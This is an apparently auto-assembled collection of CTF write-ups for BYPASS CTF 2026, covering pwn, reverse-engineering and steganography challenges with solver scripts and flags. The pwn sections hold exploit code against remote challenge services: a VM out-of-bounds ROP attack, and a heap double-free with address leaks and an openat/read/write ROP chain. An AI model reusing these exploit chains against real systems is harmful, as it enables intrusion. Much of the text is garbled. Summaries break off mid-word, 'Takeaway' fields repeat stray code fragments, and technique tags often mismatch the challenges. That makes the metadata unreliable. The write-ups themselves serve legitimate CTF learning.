- **Repository Folder:** [artifacts/PWN/cuttlefish/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/cuttlefish)
- **Key Artifacts:** `cuttlefish-handout.tar.gz`

## Challenge Overview & Key Insight
A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`

**Recon & Observations:** Analyzed provided PWN artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket.

1. Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering
2. Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo

## Key Commands / Script
```python
import sys, struct, time
sys.path.insert(0,'.')
from asm import *
from pwn import *

context.log_level = 'info'

POP_RDI     = 0x2a3e5
POP_RSI     = 0x2be51
POP_RDX_RBX = 0x90399
POP_RAX     = 0x45e40
SYSCALL_RET = 0x91206
XCHG_EDI_EAX = 0x164e3e

BIN_LEAK_IDX  = 38
LIBC_LEAK_IDX = 45
RETADDR_IDX   = 39

def build_program():
    prog = b''
    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):
        prog += LOAD_IMM(0, idx)
        prog += LOAD_IND(1, 0)
        prog += PRINT(1)
    n_slots = 44
    for i in range(n_slots):
        idx = RETADDR_IDX + i
        prog += LOAD_IMM(0, idx)
        prog += READ(1)
        prog += STORE_IND(0, 1)
    return prog, n_slots

def main():
    prog, n_slots = build_program()
    assert len(prog) <= 2048, len(prog)

# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

## Takeaway
Verified flag extraction for Cuttlefish.

---

### Reliquary

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver

## Challenge Description
> Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory

## Artifact / Resource Link
- **Repository Folder:** [artifacts/PWN/reliquary/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/reliquary)
- **Key Artifacts:** `reliquary.tar.gz`

## Challenge Overview & Key Insight
Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category...

**Recon & Observations:** Analyzed provided PWN artifacts.

## Step-by-Step Approach / Exploit / Math
Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.

1. BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory:...
2. Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working
3. Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc
4. Allocator overlap: forge(1, b"A") discard(0) forge(16, p64(0) + p64(48))
5. PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0

## Key Commands / Script
```python
# Allocator overlap
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))

# PIE leak
leak = inspect(0, 48)
meta_ptr = u64(leak[16:24])
pie = meta_ptr - 0x40e0

# libc leak
read_got = pie + 0x3fb8
read_addr = u64(readmem(read_got, 8))
libc.address = read_addr - libc.symbols["read"]

# Final ROP syscall sequence
q(G["ret"])
q(G["pop_rax"], 257)                    # openat
q(G["pop_rdi"], (-100) & 0xffffffffffffffff)
q(G["pop_rsi"], path_addr)
q(G["pop_rdx_r12"], 0, 0)
q(G["syscall"])
q(G["rax_to_rdi"])                    # returned file descriptor -> rdi
q(G["pop_rax"], 0)                     # read
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 1)                     # write
q(G["pop_rdi"], 1)
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 60)                    # exit
q(G["pop_rdi"], 0)
q(G["syscall"])
```

## Verified Flag
```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

## Takeaway
q(G["ret"]) q(G["pop_rax"], 257) # openat q(G["pop_rdi"], (-100) & 0xffffffffffffffff) q(G["pop_rsi"], path_addr) q(G["pop_rdx_r12"], 0, 0) q(G["syscall"]) q(G["rax_to_rdi"]) # returned file descriptor -> rdi q(G["pop_rax"], 0) # read q(G["pop_rsi"],...

---

## Reverse Engineering

### Clockwork Requiem

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resou

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Reverse Engineering/clockwork requiem/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/clockwork%20requiem)
- **Key Artifacts:** `Clockwork_Requiem.cvm`, `dispatch-output.txt`, `inspection-output.txt`, `solve_clockwork.py`, `solver-output.txt`

## Challenge Overview & Key Insight
A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resources:

**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.

## Step-by-Step Approach / Exploit / Math
File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left untouched. This file is saved separately in the conversation artifact directory.

1. BYPASS CTF 2026 — Solution Recovery and Technical Writeup: > > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the...
2. 1. Clockwork Requiem: Points: 250 Author: `jasuskixd`
3. Challenge Description: > A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Prov
4. Solution: #### Challenge Overview `Clockwork_Requiem.cvm` is a custom `CVM3` binary container holding a reversible 80-cell byte virtual machine (`HEAD`, `ASMB`, `TRCE`, `PROG`, `TE
5. C. Missing Information: 1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Refer

## Key Commands / Script
```python
import struct, hashlib, zlib, json

with open("/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/clockwork_requiem/Clockwork_Requiem.cvm", "rb") as f:
    _data = f.read()

_pos = 4
CHUNKS = {}
while _pos + 8 <= len(_data):
    _tag = _data[_pos:_pos+4].decode()
    _ln = struct.unpack(">I", _data[_pos+4:_pos+8])[0]
    CHUNKS[_tag] = _data[_pos+8:_pos+8+_ln]
    _pos += 8 + _ln

_arcv = CHUNKS["ARCV"]
RECS = []
_p = 0
while _p < len(_arcv):
    _ln = struct.unpack(">I", _arcv[_p:_p+4])[0]
    RECS.append(_arcv[_p+4:_p+4+_ln])
    _p += 4 + _ln

INIT = "DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667"

def open_rec_raw(seq, prev_str):
    ct = RECS[seq - 1]
    seed = b"CR" + struct.pack(">I", seq) + prev_str.encode("utf-8")
    ks = hashlib.shake_256(seed).digest(len(ct))
    pt = bytes(a ^ b for a, b in zip(ct, ks))
    return zlib.decompress(pt)

def open_rec(seq, prev_str):
    raw = open_rec_raw(seq, prev_str)
    if raw[:4] != b"CVM4":
        return [("RAW", raw)]
    tp = 4
    items = []
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}
```

## Takeaway
1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2.

---

### Hollow Automation

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, DSP / Audio

## Challenge Description
> Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engi

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Reverse Engineering/hollow automation/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/hollow%20automation)
- **Key Artifacts:** `Hollow_Automaton.cvm`

## Challenge Overview & Key Insight
Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engineering / custom VM / chained archive - Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,652,222` bytes - SHA-256: `e5a325ed1089b3e9e2927204c48e75c6ab91757819d1a756479a1d3731184ecd` - Reverse-engineering handoff document...

**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag.

1. Challenge Description: Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Re
2. Solution: #### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial s
3. Key derivation & record unwrapping from ha/chain.py: def unwrap_record(seq, previous, arcv_list=None): if arcv_list is None: arcv_list = parse_arcv(parse_sections()["ARCV"]) ct = arcv_list[seq - 1]...
4. ARCV count: 55: text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`

## Key Commands / Script
```python
# Key derivation & record unwrapping from ha/chain.py
def unwrap_record(seq, previous, arcv_list=None):
    if arcv_list is None:
        arcv_list = parse_arcv(parse_sections()["ARCV"])
    ct = arcv_list[seq - 1]
    h_in = b"HA" + struct.pack(">I", seq) + previous.encode("utf-8")
    ks = hashlib.shake_256(h_in).digest(len(ct))
    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))
    raw = zlib.decompress(pt_comp)
    items = parse_cvm4(raw)
    return items
```

## Verified Flag
```text
BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}
```

## Takeaway
text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`

---

### Jackson Gatekeeper

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, Heap / ROP Pwn

## Challenge Description
> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instruction

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Reverse Engineering/jackson gatekeeper/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/jackson%20gatekeeper)
- **Key Artifacts:** `Jackson_Gatekeeper.bin`

## Challenge Overview & Key Insight
The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered. > > Flag format: BYPASS_CTF{...} Metadata: 100 points, Author: `jasuskixd`.

**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`).

1. Challenge Description: > The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar i
2. Solution: #### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modul
3. Key derivation & page decryption from jg/chain.py: def unwrap_page(doc, num, prev_answer): salt = bytes.fromhex(doc["notebook"]["salt"]) page = doc["notebook"]["pages"][num - 1] ct =...
4. VM SOLVED! 20 programs, token=36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21: text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag:...

## Key Commands / Script
```python
# Key derivation & page decryption from jg/chain.py
def unwrap_page(doc, num, prev_answer):
    salt = bytes.fromhex(doc["notebook"]["salt"])
    page = doc["notebook"]["pages"][num - 1]
    ct = base64.b64decode(page["body"])
    key = hashlib.sha256(prev_answer.encode("utf-8") + salt).digest()
    ks = bytearray()
    ctr = 0
    while len(ks) < len(ct):
        ks.extend(hmac.new(key, struct.pack(">HI", num, ctr), hashlib.sha256).digest())
        ctr += 1
    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks[: len(ct)])))
    assert hashlib.sha256(pt).hexdigest() == page["sha256"]
    return pt.decode("utf-8")
```

## Verified Flag
```text
BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}
```

## Takeaway
text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`

---

### Pittsburgh Checkpoint

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Reverse Engineering/pittsburgh checkpoint/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/pittsburgh%20checkpoint)
- **Key Artifacts:** `Pittsburgh_Checkpoint.cvm`

## Challenge Overview & Key Insight
Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations.

**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. Layer 1 (`CVM9`): Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2.

1. 1. Pittsburgh Checkpoint: Points: 150 Author: jasuskixd
2. Challenge Description: > Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic
3. Solution: #### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzl
4. C. Missing Information: 1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the

## Key Commands / Script
```python
import hashlib
import hmac
import json
import os
import struct
import zlib

MASK = 0xFFFF

OPS = [
    "MOV", "ADD", "SUB", "XOR", "AND", "OR", "ROL", "MUL",
    "LOADI", "LOAD", "STORE", "SWAP", "JNZ", "CMPLT", "ADC", "NOT",
]


def rol16(val, shift):
    s = shift % 16
    return ((val << s) | (val >> (16 - s))) & MASK


def exec_op(op, regs, mem, pc, a, b, c, imm):
    regs = list(regs)
    mem = list(mem)
    next_pc = pc + 1
    if op == "MOV":
        regs[a] = regs[b]
    elif op == "ADD":
        regs[a] = (regs[b] + regs[c]) & MASK
    elif op == "SUB":
        regs[a] = (regs[b] - regs[c]) & MASK
    elif op == "XOR":
        regs[a] = regs[b] ^ regs[c]
    elif op == "AND":
        regs[a] = regs[b] & regs[c]
    elif op == "OR":
        regs[a] = regs[b] | regs[c]
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}
```

## Takeaway
1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the platform's category label (classified above as Reverse Engineering / Custom VM by...

---

### The Machine That Never Ran

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Heap / ROP Pwn

## Challenge Description
> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but so

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Reverse Engineering/the machine that never ran/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/the%20machine%20that%20never%20ran)
- **Key Artifacts:** `the-machine`

## Challenge Overview & Key Insight
A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. > > The attached program is the machine. Run it: it shows a tray that was set up and never wound, and asks for the tray after the spring is wound and allowed to run down.

**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag.

1. Challenge Description: > A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gon
2. Solution: #### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes c
3. C. Missing Information: 2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPAS

## Key Commands / Script
```python
import subprocess

grid = [
    "XLBBXX",
    "XBLLBX",
    "XLXXF.",
    "FXBBFL",
    "XFFX.B",
]

start_rot = [
    [0,0,0,2,3,1],
    [2,2,3,2,2,2],
    [1,2,0,3,2,0],
    [2,2,3,1,2,3],
    [3,0,3,3,0,0],
]

print("Start check:")
for r in range(5):
    s = "".join("." if grid[r][c] == "." else str(start_rot[r][c]) for c in range(6))
    print(s)

dr = [-1, 0, 1, 0]
dc = [0, 1, 0, -1]

def ports(ch, r):
    if ch == 'B':
        return {(r + 0) & 3, (r + 1) & 3}
    elif ch == 'L':
        return {(r + 0) & 3, (r + 2) & 3}
    elif ch == 'F':
        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}
    elif ch == 'X':
        return {0, 1, 2, 3}
    return set()
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}
```

## Takeaway
2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPASS CTF 2026 platform.

---

### Tweaked

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** ELF / Binary RE

## Challenge Description
> Approach-First ELF64 Reverse Engineering: .init_array ptrace Anti-Debug Unpacking, Opaque Predicate Decoy Elimination & Bijective S-Box Algebraic Inversion

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to corrupt unpacked tables whenever a debugger is attached; (2) an opaque arithmetic predicate in main (0x1240) guarding a decoy verifier...

**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Step-by-Step Approach / Exploit / Math
3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140) Registered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0), or 0xc3 (= 0x3c ^ 0xff) when traced (ptrace returns -1). Under a debugger, 0xc3 silently corrupts every unpacked table without crashing, misleading naive dynamic analysis.

1. Executive Summary: Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_a
2. Binary & Section Map: An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching...
3. Step-by-Step Reversing & Algebraic Inversion: 3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)
4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.
5. Lessons Learned & Defensive Takeaways: Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace...

## Verified Flag
```text
BYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}
```

## Takeaway
Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting.

---

## Steganography

### Breath We Lost

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last resea

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Steganography/Breath We Lost/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Breath%20We%20Lost)
- **Key Artifacts:** `The_Breath_We_Lost.zip`

## Challenge Overview & Key Insight
The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last researcher left behind a note: > > "The vocabulary is not on any single plate. Ignore what the eye can see.

**Recon & Observations:** Analyzed provided Steganography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag.

1. 1. The Breath we lost: Points: 100 Author: 4N5H-007
2. Challenge Description: > The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The
3. Solution: #### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG i
4. Save XOR bit 0 image to view: Image.fromarray(((xor_all & 1) 255).astype(np.uint8)).save('xor_lsb.png') Image.fromarray((((xor_all[:,:,0] & 1) 255)).astype(np.uint8)).save('xor_lsb_r.png') Image.fro
5. C. Missing Information: 1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on c

## Key Commands / Script
```python
python3 -c "
   from PIL import Image
   import numpy as np

   arrs = [np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]
   for i, a in enumerate(arrs, 1):
       rg = np.sum(a[:,:,0] != a[:,:,1])
       rb = np.sum(a[:,:,0] != a[:,:,2])
       gb = np.sum(a[:,:,1] != a[:,:,2])
       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')

   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]
   for bit in range(8):
       plane = (xor_all >> bit) & 1
       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')

   # Save XOR bit 0 image to view
   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')
   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')
   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')
   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')
   print('Saved xor_lsb images')
   "
```

## Verified Flag
```text
BYPASS_CTF{endure_and_survive}
```

## Takeaway
1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on challenge content). 2.

---

### Dead Air Hymn

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz,

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Steganography/Dead Air Hymn/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Dead%20Air%20Hymn)
- **Key Artifacts:** `Dead_Air_Hymn.wav`

## Challenge Overview & Key Insight
- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, 421,349 frames, 52.668625 s; uploaded in this session as `uploaded_media_1798289236337.wav`)

**Recon & Observations:** Analyzed provided Steganography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2.

1. Challenge Description: - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo,
2. Solution: #### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential st
3. C. Missing Information: 1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.

## Key Commands / Script
```python
import struct, zlib, hashlib, json, os, numpy as np

WAV_PATH = "/home/gulshan/.gemini/antigravity/brain/c4d5538d-1fac-4e3e-b5b9-ec9cb59da355/.user_uploaded/uploaded_media_1798289236337.wav"
DISPATCH = "DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762"

def extract_records():
    with open(WAV_PATH, "rb") as f:
        f.seek(1686218)
        raw = f.read(4704852)
    arr = np.frombuffer(raw, dtype="<u2")
    nibbles = (arr & 0xF).astype(np.uint8)
    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()
    recs = []
    off = 0
    while off < len(data) and len(recs) < 55:
        (ln,) = struct.unpack_from("<I", data, off)
        off += 4
        recs.append(data[off:off+ln])
        off += ln
    assert len(recs) == 55
    return recs

def decrypt_record(recs, seq, prev_str):
    ct = recs[seq - 1]
    seed = b"DH" + struct.pack(">I", seq) + prev_str.encode("utf-8")
